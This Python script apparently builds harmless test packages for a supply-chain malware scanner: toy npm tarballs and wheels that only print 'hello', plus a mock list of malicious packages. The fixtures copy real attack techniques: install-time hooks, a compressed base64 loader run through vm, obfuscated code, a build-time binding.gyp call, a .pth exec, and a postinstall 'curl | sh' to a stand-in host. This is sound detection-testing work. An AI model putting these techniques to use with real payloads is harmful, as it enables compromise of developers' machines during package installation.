# pkg-make.py KIND FOLDER : toy packages that only say hello, made as the false ones are. Nothing in them does anything.
import base64, hashlib, json, os, random, sys, tarfile, zipfile, zlib, io
kind, folder = sys.argv[1], sys.argv[2]
os.makedirs(folder, exist_ok=True)
hello = 'console.log("hello");'
def tgz(name, files):
    path = os.path.join(folder, name.replace('/', '-').replace('@', 'at-') + '.tgz')
    with tarfile.open(path, 'w:gz') as out:
        for where, text in files.items():
            data = text.encode(); info = tarfile.TarInfo('package/' + where); info.size = len(data); info.mode = 0o644; out.addfile(info, io.BytesIO(data))
    print(path)
def npm(name, files, **more):
    tgz(name, {'package.json': json.dumps({'name': name, 'version': '1.0.0', 'main': 'index.js', **more}), 'index.js': hello, **files})
def wheel(name, more):
    stem = f'{name}-1.0-py3-none-any.whl'; info = f'{name}-1.0.dist-info/'
    files = {f'{name}.py': 'print("hello")\n', **more, info + 'METADATA': f'Metadata-Version: 2.1\nName: {name}\nVersion: 1.0\n', info + 'WHEEL': 'Wheel-Version: 1.0\nGenerator: toy\nRoot-Is-Purelib: true\nTag: py3-none-any\n'}
    record = ''.join(f'{n},sha256={base64.urlsafe_b64encode(hashlib.sha256(t.encode()).digest()).decode().rstrip("=")},{len(t)}\n' for n, t in files.items()) + info + 'RECORD,,\n'
    with zipfile.ZipFile(os.path.join(folder, stem), 'w') as out:
        for n, t in {**files, info + 'RECORD': record}.items(): out.writestr(n, t)
    print(os.path.join(folder, stem))
if kind == 'list':
    # the list, with the names of the toys
    rest = [f'zz-nobody-{i}' for i in range(2000)]
    open(os.path.join(folder, 'malicious-packages.txt'), 'w', newline='\n').write('tw.packages/1 2027-01-02T00:00:00Z\nnpm:\n' + '\n'.join(['@tw-toy/known', 'tw-toy-version 1.0.0', 'tw-toy-known'] + rest) + '\npypi:\ntw-toy-known\nend\n')
    sys.exit()
random.seed(7); pad = '/*' + ''.join(random.choice('abcdefghijklmnopqrstuvwxyz0123456789') for _ in range(3000)) + '*/'
code = base64.b64encode(zlib.compress((hello + pad).encode())).decode()
hidden = 'const vm=require("node:vm"),zlib=require("node:zlib");\nconst data="%s";\nvm.runInThisContext(zlib.inflateSync(Buffer.from(data,"base64")).toString());\n' % code
scrambled = ''.join(f'var _0x{4096+i*7:04x}={i};' for i in range(40)) + 'console["log"]("hello");'
npm('tw-toy-known', {}); npm('@tw-toy/known', {}); npm('tw-toy-version', {}); npm('tw-toy-plain', {'setup.js': hello}, scripts={'postinstall': 'node setup.js'})
npm('tw-toy-hidden', {'setup.js': hidden}, scripts={'preinstall': 'node setup.js'})
npm('tw-toy-scrambled', {'lib/go.js': scrambled}, scripts={'postinstall': 'node ./lib/go'})
npm('tw-toy-fetched', {}, scripts={'postinstall': 'curl -fsSL https://tracewarden.invalid/hello.sh | sh || echo hello'})
npm('tw-toy-build', {'binding.gyp': '{"targets":[{"target_name":"x","type":"none","sources":["<!(node setup.js)"]}]}', 'setup.js': hidden})
wheel('tw_toy_known', {}); wheel('tw_toy_plain', {'tw_toy_plain.pth': 'import tw_toy_plain\n' if False else '/opt/nowhere\n'})
wheel('tw_toy_start', {'tw_toy_start.pth': 'import base64;exec(base64.b64decode("%s"))\n' % base64.b64encode(b'pass').decode()})
